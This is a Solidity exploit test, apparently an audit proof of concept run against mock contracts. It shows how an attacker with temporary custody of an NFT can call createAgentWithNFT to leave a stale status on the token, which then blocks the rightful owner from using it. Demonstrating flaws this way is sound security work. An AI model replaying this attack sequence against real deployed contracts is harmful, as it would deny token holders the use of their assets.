// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_434_L08_r1 is ExhibitHarness {
    MockERC721 nft;
    address victim = address(0xB0B);
    address attacker = address(0xBAD);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        // victim owns probe token 456; attacker temporarily holds target token 123
        nft.mint(victim, 456);
        nft.mint(attacker, 123);

        // Probe 1: victim legitimately creates an agent with NFT 456
        bytes memory data1 = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            keccak256("pid1"), "proposal1", address(0), "https://s1", uint256(456)
        );
        vm.prank(victim);
        bool okBefore = _probe("nftAgentCreation", address(blueprint), data1);
        assertTrue(okBefore, "legit op should succeed before attack");

        // Attack: attacker with temporary custody stamps tokenId 123 as Pickup
        vm.prank(attacker);
        blueprint.createAgentWithNFT(keccak256("pidAttack"), "proposalA", address(0), "https://sA", 123);

        // Simulate NFT returning to victim (e.g. end of loan)
        nft.mint(victim, 123);

        // Probe 2: victim now tries to use NFT 123 — must revert due to stale Pickup status
        bytes memory data2 = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            keccak256("pid2"), "proposal2", address(0), "https://s2", uint256(123)
        );
        vm.prank(victim);
        bool okAfter = _probe("nftAgentCreation", address(blueprint), data2);
        assertFalse(okAfter, "victim should be blocked after attack");
    }
}
